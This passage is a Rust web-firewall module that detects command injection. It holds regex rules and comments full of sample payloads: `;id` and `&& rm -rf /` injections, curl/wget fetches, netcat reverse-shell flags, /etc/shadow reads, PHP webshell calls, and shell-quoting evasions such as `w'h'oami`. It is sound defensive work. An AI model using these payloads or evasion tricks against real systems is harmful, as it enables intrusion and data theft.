use std::ops::Range;
use std::sync::LazyLock;

use regex::{Regex, RegexSet};
use waf_common::{DetectionResult, Phase, RequestCtx};

use super::lane1_match::{self, DFA_2_MIB, Lane1Regex};
use super::{Check, Lane1BodyBudget, Lane1Detector};

static RCE_DESCS: &[&str] = &[
    "shell command via pipe/semicolon (|; with command)",
    "$() command substitution",
    "backtick command substitution",
    "/etc/passwd path traversal",
    "/proc/self LFI",
    "/etc/shadow LFI",
    "&& chained command execution",
    "PHP code injection (<?php)",
    "cmd.exe execution",
    "PowerShell execution",
    "base64_decode() (common in webshells)",
    "system() call",
    "exec() call",
    "passthru() call",
    "shell_exec() call",
    "popen() call",
    "Windows %SYSTEMROOT%",
    "curl to external host (possible SSRF/C2)",
    "wget to external host",
    "nc/netcat reverse shell",
    "interpreter exec flag (sh -c / python -c / perl -e)",
];

// ── RCE-001 — separator followed by a shell command ──────────────────────────
//
// The original pattern was a bare `[|;`]\s*(cat|ls|…|id|…)` and blocked
// any text that merely *contained* a pipe next to a common word:
// `name | id | email` (an API field list), a markdown table row
// `| id | name | php |`, a cookie string `sid=abc; id=42`, or the
// inline code span `` `ls -la` `` in a doc. That is a 403 on ordinary
// business traffic, so the pattern now demands the *structure* of an
// injection instead of the presence of a word. Three discriminations,
// all of them things a regex can still see:
//
//  1. **Value-boundary prefix** — the separator must directly follow ONE
//     unbroken token that itself starts at a value boundary (start of
//     input, `=`, `"`, `:`, `,`, `[`, `{`, `(`, `?`, `'`). An injected
//     payload is appended to a parameter value (`?cmd=1;id`,
//     `{"cmd":"x|whoami"}`), so the data always sits directly in front
//     of the separator. Prose and tables put whitespace there
//     (`name | id`, `cd /tmp && rm -rf build`, `` Use `ls -la` ``) and
//     no longer match. This is the regex-level stand-in for the AST
//     rule's "leading stage must be a bare injected value"
//     (`rce_ast.cmd_chain_injection` in content_security/detectors.rs).
//  2. **Lower-case only** — only a lower-case name actually executes on
//     a POSIX backend, so dropping `(?i)` removes title-cased prose
//     (`Alexa | Echo Dot`, `Status | ID`) for free.
//  3. **Command class decides how much context is required**:
//       * unambiguous names (`whoami`, `mkfifo`, `wget`, …) are never
//         field names, so a bare occurrence is enough;
//       * ambiguous names (`id`, `cat`, `ls`, `php`, `base64`, `rm`,
//         `echo`, …) are ordinary words, so they need either a non-pipe
//         separator (`;`, `&&`, backtick, `||` — `x;id`) or an argument
//         (`x|base64 -d`, `1|echo pwned`). `?sort=name|id` and
//         `{"encoding":"hex|base64"}` stay clean;
//       * destructive/exfil names (`rm`, `chmod`, `dd`, `curl`, …) get
//         the one relaxation that lets blanks sit before the separator,
//         but only with a flag or path argument — this is what makes
//         `x && rm -rf /` visible to Lane1 while a pasted transcript
//         (`cd /tmp && rm -rf build`) still passes, because its separator
//         follows a *second* token, not the value head.
//
// A trailing `[^\w=.|-]`/end guard keeps `;id=42` (a cookie pair) and
// `|id|name|` (a field list) out while `;id` at the end of a value and
// `;id ` in front of an argument still fire.
//
// A shell skips any number of spaces and tabs after a separator and between a
// command and its argument, so those runs are unbounded here and in every
// shape below (`127.0.0.1;      id`). The space or tab between the value head
// and the separator stays refused in branches (a)-(c): that is what keeps
// `name | id` clean. A no-break space, vertical tab, CR or other blank that is
// not a space, tab or line feed is different: prose does not put one there,
// while the value-like head stops at it and a shell reads it as part of the
// word in front of the separator. Branch (d) admits it in its run in front of
// the separator; the bare forms are shape 7 below.
//
// Four further shapes are recognised, each scoped so the prose and field-list
// cases above stay clean. They are separate patterns ([`RCE_001_PIPE`],
// [`RCE_001_LINE`], [`RCE_001_QUOTED`], [`RCE_001_PAD`]) reported as RCE-001,
// not alternatives of this one: added to [`RCE_SET`] they multiply the states
// its lazy DFA has to build, and on a 64 KiB body the set falls off the DFA
// and runs some 90 times slower. On their own each costs about as much as one
// more pass of the set, and each runs only on a value that holds the
// characters it needs.
//
//  4. **A lone `|` in front of an ambiguous name** (`127.0.0.1|id`). Branch (b)
//     refuses a single pipe because `?sort=name|id` is a field list, and that
//     stays true: the token in front of the pipe has to look like the value an
//     injection is appended to (it ends in a digit, as an address, port or id
//     does, or carries an inner `.` or `/`, as a host name or a path does), or
//     the pipe has to open the value. A word such as `name` qualifies for
//     neither, and a markdown row `| id |` is excluded by allowing no space
//     between an opening pipe and the command.
//  5. **A newline (CR or LF) as the separator**, for every command class. A
//     shell reads a line break as `;`, but multi-line prose puts one after
//     every line, so this branch takes the value-like head of (4), or a value
//     that opens with the line break, and asks more of what follows: an
//     unambiguous name must end the line or be followed by whitespace or a
//     separator, and an ambiguous one must stand alone on its line or carry a
//     flag, path or numeric argument. `Skills:\npython`, `Hello\ncat food`,
//     a YAML `id: 5` line and a pretty-printed JSON `"id": 1` key all stay
//     clean. A shell skips blank lines and trailing blanks, so any number of
//     blanks may precede the break and any number of further breaks or blanks
//     may follow it (`127.0.0.1 \n\nid`). Any blank other than a line break
//     counts in front of the break, a no-break space included: the value-like
//     head stops at it, and a shell does not run it as part of the command
//     word. A separator may also end the line (`127.0.0.1;\nid`,
//     `127.0.0.1 &&\n  id`), since the shell then reads the command on the
//     next line, and the run in front of that separator may hold a CR
//     (`127.0.0.1\r;\nid`); a CR with no separator behind it is the break
//     itself. The head stays value-like, so a multi-line `;` list
//     (`pets=dog;\ncat;\nfish`) stays clean.
//  6. **A command word wrapped whole in quotes right behind a separator**
//     (`127.0.0.1;'curl' http://…`). The shell strips the quotes, but the
//     same text is a quoted CSV field (`"a";"id"`) or a JSON string, so this
//     shape takes RCE-001's value-boundary prefix and a separator, and then
//     asks for an argument that looks like one: a flag, or a token holding a
//     `/`, `.`, `:` or digit. `whoami` and `uname` need no argument, but then
//     must end the value (or the JSON string holding it) or be followed by
//     another separator, so `x;'whoami' is a command` stays clean.
//  7. **A blank other than a space, tab or line feed in front of the
//     separator, with the command bare behind it**, in three branches:
//       * (e) behind any head, a run of Unicode blanks, VT or FF, then a
//         non-pipe separator with the command directly behind it
//         (`127.0.0.1\u{a0};id`), so French typography
//         (`Bonjour\u{a0}; cat est un chat`) stays clean;
//       * (f) behind any head, a run holding a CR, then any separator, with
//         blanks allowed after it (`127.0.0.1\r; id`). Prose and CSV put the
//         CR in front of an LF, which this run does not take;
//       * (g) behind the value-like head of shape 4, a run holding any blank
//         but a space, tab or line feed, then any separator, with blanks
//         allowed after it (`127.0.0.1\u{a0}; id`, `127.0.0.1\u{a0}|id`).
//
// [`RceCheck::check`] also runs all five over a copy of each value with the
// shell's word-splitting quotes, empty expansions and line continuations
// removed (see [`without_shell_quoting`]), so `w'h'oami`, `c"u"rl`,
// `who$()ami` and `;$1 id` read as the commands a shell would run.
//
// The run after an opener in the value-boundary prefix holds no opener (the
// "last opener" form). The old run allowed them, but every opener is itself a
// run char, so a match whose run holds one is also a match that starts at the
// last such opener, with a shorter opener-free run and the same end; the
// narrowed form matches the same values and keeps the lazy DFA small. The same
// holds for the first run of the pipe, line and padded-separator heads, and for
// RCE-003 and RCE-007, which share the prefix.
const RCE_001: &str = concat!(
    // (1) value-boundary prefix
    r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`=?:,"'\[{(]{0,64})"#,
    r"(?:",
    // (a) any separator + unambiguous command, bare
    r"[|;&`]{1,2}[ \t]*",
    r"(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh)",
    r"(?:$|[^\w=.|-])",
    r"|",
    // (b) non-pipe separator + ambiguous command, bare
    r"(?:[;&`]{1,2}|\|\|)[ \t]*",
    r"(?:cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r"(?:$|[^\w=.|-])",
    r"|",
    // (c) any separator + ambiguous command carrying an argument
    r"[|;&`]{1,2}[ \t]*",
    r"(?:cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r#"[ \t]+[^\s;|&"'\]}]"#,
    r"|",
    // (d) blanks other than a line feed tolerated before the separator, but
    //     only for a destructive/exfil command with a flag or path argument
    r"[^\S\n]*[|;&`]{1,2}[ \t]*",
    r"(?:rm|chmod|chown|mkfifo|dd|shred|nc|ncat|netcat|wget|curl|base64|bash|sh|zsh|python[23]?|perl|ruby|php|cat)",
    r"[ \t]+(?:[^\s;|&]{1,40}[ \t]+){0,1}(?:[-+]{1,2}[a-z0-9]|[^\s;|&]{0,40}/)",
    r")",
);

/// RCE-001 shape 4: a lone `|` before an ambiguous command, behind a
/// value-like head or opening the value.
const RCE_001_PIPE: &str = concat!(
    r#"(?:^|[=?:,"'\[{(])"#,
    r#"(?:(?:[^\s|;&`=?:,"'\[{(]{0,63}[0-9]|[^\s|;&`=?:,"'\[{(]{0,64}[./][A-Za-z0-9_-][^\s|;&`]{0,64})\|[ \t]*|\|)"#,
    r"(?:cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r"(?:$|[^\w=.|-])",
);

/// RCE-001 shape 5: a line break as the separator, behind a value-like head or
/// opening the value, optionally with a separator and blanks in front of it.
/// The run in front of such a separator may hold a CR; with no separator, a CR
/// is the break.
const RCE_001_LINE: &str = concat!(
    r#"(?:(?:^|[=?:,"'\[{(])(?:[^\s|;&`=?:,"'\[{(]{0,63}[0-9]|[^\s|;&`=?:,"'\[{(]{0,64}[./][A-Za-z0-9_-][^\s|;&`]{0,64})|^|=)"#,
    r"(?:[^\S\n]*(?:[;&`]{1,2}|\|\|?)[^\S\r\n]*|[^\S\r\n]*)[\r\n][\r\n \t\x0b\x0c]*",
    r"(?:(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh)(?:$|[\s;|&`])",
    r"|(?:cat|ls|dir|sh|fish|nc|netcat|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64|chown|dd|shred)",
    r"(?:[ \t]*(?:$|[\r\n;|&`])|[ \t]+(?:[-+]{1,2}[A-Za-z0-9]|[^\s;|&`]{0,40}/|[0-9])))",
);

/// RCE-001 shape 6: a command word wrapped whole in quotes right behind a
/// separator, followed by an argument, or (`whoami`, `uname`) by the end of the
/// value or another separator. A `"` counts as the end of the value: it closes
/// the JSON string the value sits in (`{"host":"1;'whoami'"}`).
///
/// Any run of blanks other than a line feed may sit in front of the separator
/// (`127.0.0.1    ;'curl' …`), as RCE-018/019 allow for the unquoted twin; a
/// vertical tab, form feed, CR or no-break space counts as a blank there,
/// because the value-like head stops at it while a shell reads it as part of
/// the word in front of the separator. A double quote may carry the backslash
/// JSON escapes it with (`{"host":"1;\"curl\" …"}`), because Lane 1 reads a
/// JSON body undecoded; the `\` of a closing `\"` also ends an argument-less
/// `whoami` or `uname`.
const RCE_001_QUOTED: &str = concat!(
    r#"(?:^[^\s|;&`]{0,64}|[=?:,"'\[{(][^\s|;&`=?:,"'\[{(]{0,64})[^\S\n]*"#,
    r"(?:[;&`\r\n]{1,2}|\|\|?)[ \t]*",
    r#"(?:(?:'(?:whoami|uname)'|\\?"(?:whoami|uname)\\?")[ \t]*(?:$|[;|&`\r\n"\\])"#,
    r"|(?:'(?:whoami|uname|curl|wget|nc|ncat|netcat|nmap|bash|zsh|sh|python[23]?|perl|ruby|php|cat|rm|chmod|base64|mkfifo)'",
    r#"|\\?"(?:whoami|uname|curl|wget|nc|ncat|netcat|nmap|bash|zsh|sh|python[23]?|perl|ruby|php|cat|rm|chmod|base64|mkfifo)\\?")"#,
    r#"[ \t]+(?:[-+]{1,2}[a-z0-9]|[^\s;,'"|&]{0,40}[/.:0-9]))"#,
);

/// RCE-001 shape 7: a blank other than a space, tab or line feed in front of
/// the separator, with the command bare behind it; see branches (e)-(g) in the
/// shape list above. Every branch needs a CR, VT, FF or non-ASCII blank and a
/// separator, which is what [`Rce001::may_hold_a_padded_separator`] checks.
const RCE_001_PAD: &str = concat!(
    r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`=?:,"'\[{(]{0,64})"#,
    r"(?:",
    // (e) a run of Unicode blanks, VT or FF, then a non-pipe separator
    r"[^\S \t\r\n]+(?:[;&`]{1,2}|\|\|)",
    r"|",
    // (f) a run holding a CR, then any separator and blanks
    r"[^\S\n]*\r[^\S\n]*(?:[;&`]{1,2}|\|\|?)[ \t]*",
    r")",
    r"(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh",
    r"|cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r"(?:$|[^\w=.|-])",
    r"|",
    // (g) a value-like head, a run holding a blank other than a space, tab or
    //     line feed, then any separator and blanks
    r#"(?:^|[=?:,"'\[{(])(?:[^\s|;&`=?:,"'\[{(]{0,63}[0-9]|[^\s|;&`=?:,"'\[{(]{0,64}[./][A-Za-z0-9_-][^\s|;&`]{0,64})"#,
    r"[^\S\n]*[^\S \t\n][^\S\n]*(?:[;&`]{1,2}|\|\|?)[ \t]*",
    r"(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh",
    r"|cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r"(?:$|[^\w=.|-])",
);

/// Fail-closed compile result (Low-1): see the equivalent comment in
/// `sql_injection.rs` for the full rationale. `None` means the pattern set
/// failed to compile; `check()` then treats every request as a match
/// (fail-closed) instead of falling back to `RegexSet::empty()`, which would
/// match nothing and fail open.
static RCE_SET: LazyLock<Option<RegexSet>> = LazyLock::new(|| RCE_SET_REGEX.build_set());

/// [`RCE_SET`] as declared: its patterns and its lazy DFA cache capacity.
const RCE_SET_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE set",
    patterns: RCE_PATTERNS,
    set: true,
    finds: false,
    dfa_size_limit: RCE_SET_DFA_SIZE_LIMIT,
};

/// [`RCE_SET`]'s lazy DFA cache capacity, per thread. The set fills 7.9 MiB
/// over the DFA stability corpus without a cache clear, and its worst single
/// input (`tok-rce`) 2.8 MiB; at 4 MiB the corpus run gives up. RCE-020 is kept
/// out of it (see [`RCE_020`]): inside, one input built against RCE-020 filled
/// 13.1 MiB on its own.
const RCE_SET_DFA_SIZE_LIMIT: usize = 8 << 20;

/// The lazy DFA cache capacity of each RCE-001 matcher, per thread. Over the
/// DFA stability corpus the base pattern fills 1.05 MiB and the quoted shape
/// 0.55 MiB; at 2 MiB the base pattern thrashed on benign prose.
const RCE_001_DFA_SIZE_LIMIT: usize = 4 << 20;

/// The rule (RCE-001 is 0) each [`RCE_SET`] pattern reports, by set index.
/// RCE-002 (rule 1) is matched by [`lane1_match::rce_002`] instead, and
/// RCE-020 (rule 19) by [`RCE_020_RE`].
const RCE_RULE_OF_SET: [usize; 19] = [0, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 20];

/// RCE-002's rule index.
const RCE_002_RULE: usize = 1;

/// RCE-001's rule index, also reported by its standalone shapes.
const RCE_001_RULE: usize = 0;

const RCE_PATTERNS: &[&str] = &[
    RCE_001,
    // ── RCE-002 — $() command substitution ───────────────────────────────
    // `$ (…)` with a space is NOT command substitution in any shell, so the
    // original `\$\s*\(` only added false positives on prose
    // (`total is $ (USD) 42`). Requiring the tight `$(` and rejecting a
    // following `.`/`(` also clears the single most common benign hit:
    // jQuery (`$(document).ready(…)`, `$('#a').val(1)`).
    //
    // The pattern, `\$\([^)]{1,200}\)(?:$|[^.(])`, is matched in code by
    // `lane1_match::rce_002`: its bounded gap multiplies the states of the
    // set's lazy DFA.
    // ── RCE-003 — backtick command substitution ──────────────────────────
    // `` `[^`]{1,200}` `` matched every markdown inline code span, i.e. a
    // 403 on any doc/comment/issue body. Same value-boundary prefix as
    // RCE-001 (an injected `` `id` `` sits directly behind the value head,
    // a code span in prose does not) plus the requirement that the span
    // actually starts with a command word.
    //
    // The boundary after the command word was `\b[^`]{0,200}` (WB-5, see
    // `lane1_match`): it needs a non-word char after the word's last letter,
    // which is the closing backtick when the run is empty and the run's first
    // char otherwise.
    concat!(
        r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`=?:,"'\[{(]{0,64})"#,
        r"`[ \t]*(?:/[a-z][a-z0-9/_.-]{0,24}/)?",
        r"(?:cat|ls|dir|id|whoami|uname|wget|curl|nc|ncat|nmap|bash|sh|zsh|python[23]?|perl|ruby|php",
        r"|rm|chmod|mkfifo|echo|base64|touch|mv|cp|dd|env|printenv|hostname|ifconfig|netstat|ps|which",
        r"|system|exec|powershell|cmd)",
        r"(?:`|[^`\w][^`]{0,199}`)",
    ),
    // Sensitive file paths
    r"(?i)/etc/passwd",
    r"(?i)/proc/self",
    r"(?i)/etc/shadow",
    // ── RCE-007 — `&&` chained command ───────────────────────────────────
    // Same value-boundary prefix as RCE-001 (see there), which is what
    // separates an injected `?x=1 && ls` from a pasted transcript
    // (`cd /tmp && ls`) or prose. Because the prefix already does the
    // filtering, a *bare* command with blanks around `&&` is safe to keep
    // here — that is the one shape RCE-001 branch (a)/(b) cannot see. The
    // run in front of `&&` is any blank but a line feed, a CR included. The
    // trailing boundary is WB-2.
    concat!(
        r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`=?:,"'\[{(]{0,64})[^\S\n]*"#,
        r"&&[ \t]*(?:cat|ls|wget|curl|bash|sh|nc|nmap|python|perl|ruby|rm|chmod|echo|base64|mkfifo)(?:$|\W)",
    ),
    // PHP opening tag
    r"<\?php",
    // ── RCE-009 — cmd.exe ────────────────────────────────────────────────
    // The bare word blocked every Windows incident ticket that names the
    // binary ("cmd.exe crashed on the CI runner"). An execution attempt is
    // either a full path to the binary or an invocation with a switch.
    // WB-2 ends the first alternative; the boundary of the second always
    // held (WB-3), a non-word char follows `exe` there.
    r"(?i)(?:[\\/]cmd\.exe(?:$|\W)|cmd\.exe[\s\x22']{0,4}[/-][a-z])",
    // ── RCE-010 — PowerShell ─────────────────────────────────────────────
    // Same reasoning: `\bpowershell\b` blocked "run the powershell script".
    // Require the invocation shape (a path, or a switch such as `-nop`,
    // `-enc`, `-w hidden`). WB-2 ends the first alternative, WB-1 opens the
    // second, and its boundary before the switch always held (WB-3).
    r"(?i)(?:[\\/]powershell(?:\.exe)?(?:$|\W)|(?:^|\W)powershell(?:\.exe)?[\s\x22']{0,4}[-/][a-z])",
    // PHP functions commonly used in webshells (WB-1 for these five)
    r"(?i)(?:^|\W)base64_decode\s*\(",
    r"(?i)(?:^|\W)system\s*\(",
    // `exec(` — but not the JavaScript method call `re.exec(s)` /
    // `$exec(`, which is ordinary code in a snippet-sharing or code-review
    // payload. A PHP webshell `exec($_GET['c'])` still fires.
    r"(?i)(?:^|[^\w.$])exec\s*\(",
    r"(?i)(?:^|\W)passthru\s*\(",
    r"(?i)(?:^|\W)shell_exec\s*\(",
    r"(?i)(?:^|\W)popen\s*\(",
    // Windows %SYSTEMROOT%
    r"(?i)%SystemRoot%",
    // ── RCE-018/019 — curl / wget fetching an external URL ───────────────
    // `\bcurl\s+https?://` blocked every API-documentation payload that
    // shows a copy-paste example, which is the single most common body an
    // API/dev-tools product receives. What makes a fetch an attack is that
    // it is *chained onto something else* — a separator in front of it —
    // not that a URL follows the word. The chained form is what RCE-001
    // branch (d) sees too; these keep their own rule id for the flagged
    // variants (`;curl -sk -o /tmp/p https://…`).
    r"(?i)[|;&`][ \t]*curl[ \t]+(?:-{1,2}[a-z]{1,12}[ \t]+){0,4}https?://",
    r"(?i)[|;&`][ \t]*wget[ \t]+(?:-{1,2}[a-z]{1,12}[ \t]+){0,4}https?://",
    // RCE-020 is matched by [`RCE_020_RE`], outside the set.
    // Interpreter exec flag: `sh -c id`, `bash -c "..."`, `python -c "..."`,
    // `perl -e`, `ruby -e`, `node -e`, `--command`/`-eval` variants. Plain
    // command injection through an interpreter that carries no shell
    // metacharacter otherwise slips past every pattern above. WB-1, WB-2.
    r"(?i)(?:^|\W)(?:sh|bash|zsh|ksh|dash|ash|busybox|python[0-9.]*|perl|ruby|node|nodejs|php|pwsh|powershell)\s+-{1,2}(?:c|e|eval|command)(?:$|\W)",
];

// ── RCE-020 — netcat reverse / bind shell ────────────────────────────────────
// The original `\bnc\b.*-[el]` had an unbounded `.*`: any text containing the
// token `nc` and, anywhere later in the same value, a `-e`/`-l` matched
// (`{"state":"nc","tag":"e-learning"}`). The flag has to belong to the same
// invocation, so it must arrive within a few argument tokens. WB-1, WB-2 (see
// `lane1_match`).
//
// It is a standalone pattern, not a member of [`RCE_SET`]: inside the set its
// token run multiplies the states of the value-boundary prefix that RCE-001,
// RCE-003 and RCE-007 share, so that one 64 KiB input built against it filled
// 13.1 MiB of the set's lazy DFA cache. On its own it fills 0.6 MiB. It runs
// only when no lower rule has matched, on a value that holds the `-` it needs,
// so the rule reported for a value is the same as when it was in the set.
const RCE_020: &str = r"(?i)(?:^|\W)nc(?:at)?[ \t]+(?:[^\s;|&]{1,40}[ \t]+){0,4}-[el](?:$|\W)";

/// RCE-020 compiled on its own; `None` fails closed exactly as a failed set does.
static RCE_020_RE: LazyLock<Option<Regex>> = LazyLock::new(|| RCE_020_REGEX.build());

/// [`RCE_020_RE`] as declared, at the default lazy DFA cache capacity.
const RCE_020_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-020",
    patterns: &[RCE_020],
    set: false,
    finds: false,
    dfa_size_limit: DFA_2_MIB,
};

/// RCE-020's rule index.
const RCE_020_RULE: usize = 19;

/// RCE-001's five patterns as standalone matchers: the four scoped shapes for
/// every value, and all five for the copy of a value with its word-splitting
/// quotes, empty expansions and line continuations removed.
struct Rce001 {
    base: Regex,
    pipe: Regex,
    line: Regex,
    quoted: Regex,
    pad: Regex,
}

impl Rce001 {
    /// Shapes 4, 5, 6 and 7, each only on a value that holds its separator
    /// (and, for shape 6, a quote; for shape 7, the blank it needs).
    fn scoped_shapes_match(&self, value: &str) -> bool {
        (value.contains('|') && self.pipe.is_match(value))
            || (value.contains(['\r', '\n']) && self.line.is_match(value))
            || (value.contains(['\'', '"'])
                && value.contains([';', '&', '|', '`', '\r', '\n'])
                && self.quoted.is_match(value))
            || (Self::may_hold_a_padded_separator(value) && self.pad.is_match(value))
    }

    /// Whether `value` can match shape 7 at all: every branch needs a blank in
    /// `[^\S \t\n]`, which is a CR, VT or FF or a character that starts with a
    /// byte of at least 0x80, and one of the separators `;`, `&`, `|` and a
    /// backtick.
    fn may_hold_a_padded_separator(value: &str) -> bool {
        value.bytes().any(|b| matches!(b, b'\r' | 0x0b | 0x0c) || b >= 0x80) && value.contains([';', '&', '|', '`'])
    }

    /// Every RCE-001 shape.
    fn any_shape_matches(&self, value: &str) -> bool {
        self.base.is_match(value) || self.scoped_shapes_match(value)
    }
}

/// Compiled from the same constants as the set entry, so the two cannot drift;
/// `None` fails closed exactly as a failed set does.
static RCE_001_MATCHERS: LazyLock<Option<Rce001>> = LazyLock::new(|| {
    Some(Rce001 {
        base: RCE_001_BASE_REGEX.build()?,
        pipe: RCE_001_PIPE_REGEX.build()?,
        line: RCE_001_LINE_REGEX.build()?,
        quoted: RCE_001_QUOTED_REGEX.build()?,
        pad: RCE_001_PAD_REGEX.build()?,
    })
});

/// The five RCE-001 matchers as declared.
const RCE_001_BASE_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001",
    patterns: &[RCE_001],
    set: false,
    finds: false,
    dfa_size_limit: RCE_001_DFA_SIZE_LIMIT,
};
const RCE_001_PIPE_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 pipe shape",
    patterns: &[RCE_001_PIPE],
    ..RCE_001_BASE_REGEX
};
const RCE_001_LINE_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 line shape",
    patterns: &[RCE_001_LINE],
    ..RCE_001_BASE_REGEX
};
const RCE_001_QUOTED_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 quoted shape",
    patterns: &[RCE_001_QUOTED],
    ..RCE_001_BASE_REGEX
};
const RCE_001_PAD_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 padded separator shape",
    patterns: &[RCE_001_PAD],
    ..RCE_001_BASE_REGEX
};

/// `value` with the empty shell expansions, the line continuations and the
/// shell quoting that splits a word removed, or `None` when nothing was
/// removed, so the common case allocates nothing.
///
/// Empty expansions go first (see [`without_empty_expansions`]), so the
/// quoting they leave behind (`wh$'o'ami` becomes `wh'o'ami`, `;"$1"id`
/// becomes `;""id`) is removed as below.
fn without_shell_quoting(value: &str) -> Option<String> {
    let expanded = without_empty_expansions(value);
    let text = expanded.as_deref().unwrap_or(value);
    without_split_quotes(text).or(expanded)
}

/// `value` with the shell expansions that expand to nothing removed, and with
/// the `$` of an ANSI-C quote dropped so `$'…'` reads as a plain `'…'`; `None`
/// when there is neither.
///
/// Outside a function `$@`, `$*` and `$!` (no background job has run) are
/// empty, and so are `$()` and `${}`, so a shell joins `w$@hoami` and
/// `who$()ami` back into `whoami`. An empty pair of backticks expands to
/// nothing as well, but a backtick is also RCE-001's separator and a run of
/// three opens a Markdown code fence, so a pair is dropped only between two
/// word characters (`w``hoami`). The positional parameters `$1` to `$9` are
/// empty in `sh -c '…'` run with no arguments, so they are dropped wherever
/// they stand: inside a word (`w$1hoami`), at its start (`;$1whoami`), in a
/// run (`w$1$2hoami`), as a word of their own (`;$1 id`), and in front of a
/// separator, a quote or the end of the value (`;$1;id`, `;"$1"id`). A `$1`
/// followed by `.` or `,` is a price (`$1.50`, `$1,000`) and stays. `$0` is
/// never dropped: it expands to the shell's name. The braced forms `${1}` to
/// `${999999}` (no leading zero), `${@}`, `${*}` and `${!}` are dropped whole.
fn without_empty_expansions(value: &str) -> Option<String> {
    if !value.contains(['$', '`']) {
        return None;
    }
    let bytes = value.as_bytes();
    let word_at = |k: Option<usize>| k.and_then(|k| bytes.get(k)).copied().is_some_and(is_shell_word);

    // Byte offsets to drop, ascending; every one is an ASCII byte.
    let mut drop = Vec::new();
    let mut at = 0;
    while let Some(&b) = bytes.get(at) {
        let len = match (b, bytes.get(at + 1), bytes.get(at + 2)) {
            (b'$', Some(b'@' | b'*' | b'!'), _) => 2,
            (b'$', Some(b'('), Some(b')')) | (b'$', Some(b'{'), Some(b'}')) => 3,
            (b'$', Some(b'{'), Some(_)) => empty_braced_parameter(bytes.get(at..).unwrap_or_default()),
            (b'$', Some(b'\''), _) => 1,
            // `$1`-`$9`, unless a `.` or `,` makes it a price.
            (b'$', Some(b'1'..=b'9'), next) if !matches!(next, Some(b'.' | b',')) => 2,
            // An empty backtick pair, only between word characters.
            (b'`', Some(b'`'), _) if word_at(at.checked_sub(1)) && word_at(Some(at + 2)) => 2,
            _ => 0,
        };
        drop.extend(at..at + len);
        at += len.max(1);
    }
    (!drop.is_empty()).then(|| without_offsets(value, &drop))
}

/// The length of the empty braced parameter that `text` starts with, or 0:
/// `${N}` with N one to six digits and no leading zero, `${@}`, `${*}` or
/// `${!}`.
fn empty_braced_parameter(text: &[u8]) -> usize {
    match text {
        [b'$', b'{', b'@' | b'*' | b'!', b'}', ..] => 4,
        [b'$', b'{', b'1'..=b'9', rest @ ..] => {
            let digits = rest.iter().take(5).take_while(|b| b.is_ascii_digit()).count();
            if rest.get(digits) == Some(&b'}') { digits + 4 } else { 0 }
        }
        _ => 0,
    }
}

/// `value` without the bytes at `drop` (ascending offsets of ASCII bytes, so
/// each is also the offset of a whole `char`).
fn without_offsets(value: &str, drop: &[usize]) -> String {
    value
        .char_indices()
        .filter(|(at, _)| drop.binary_search(at).is_err())
        .map(|(_, c)| c)
        .collect()
}

/// `value` with the line continuations, the empty quote pairs next to a word
/// and the shell quoting that splits a word removed, or `None` when nothing
/// was removed.
///
/// A shell joins `w\<LF>hoami` and `w""hoami` into `whoami`, so a backslash
/// followed by a line feed is dropped together with it, and so is an empty
/// pair `""` or `''` with a word byte directly in front of it or behind it.
/// A pair with no word byte next to it (`Use "" for empty`, `"",""`) stays.
/// These joins are found in the same scan as the words below and apply first:
/// a word goes on across a join (`w'h""o'ami` is one word).
///
/// A shell also joins `w'h'oami`, `c"u"rl`, `n\c` and `who^ami` (the last
/// under `cmd.exe`) back into `whoami`, `curl`, `nc` and `whoami`; this is the
/// quote-removal half of the `ModSecurity` `t:cmdLine` transformation. It is
/// applied the way a shell applies it, one word at a time (a run of letters,
/// digits, `_` and quoting characters), and only where it changes a word:
///
/// * a `'` or `"` is removed only when the word holds an even number of that
///   quote and at least one of them sits between two word characters. That is
///   quote splitting. A quote that only wraps a whole word (`"id"`, a CSV field
///   or a JSON string) and a lone apostrophe (`i'd`, `user's`) are left alone,
///   so `"name";"id"` does not turn into `name;id`;
/// * a `\` or `^` is removed only between two word characters.
///
/// The other half of `t:cmdLine`, mapping `;` and `,` to a space, is
/// deliberately not applied: RCE-001 anchors on `;` as a command separator, so
/// mapping it away would hide `;w'h'oami` from the very pattern this copy
/// exists for.
fn without_split_quotes(value: &str) -> Option<String> {
    let bytes = value.as_bytes();
    if !bytes.iter().copied().any(is_shell_quoting) {
        return None;
    }
    let word_at = |k: Option<usize>| k.and_then(|k| bytes.get(k)).copied().is_some_and(is_shell_word);

    // Byte offsets to drop. Every one is an ASCII byte, so it is also the
    // offset of a whole `char`.
    let mut drop = Vec::new();
    let mut word = ShellWord::default();
    let mut at = 0;
    while let Some(&b) = bytes.get(at) {
        let joined = match (b, bytes.get(at + 1)) {
            (b'\\', Some(b'\n')) => 2,
            (b'"', Some(b'"')) | (b'\'', Some(b'\'')) if word_at(at.checked_sub(1)) || word_at(Some(at + 2)) => 2,
            _ => 0,
        };
        if joined > 0 {
            word.cut(at);
            drop.extend(at..at + joined);
            at += joined;
            continue;
        }
        if is_shell_word(b) || is_shell_quoting(b) {
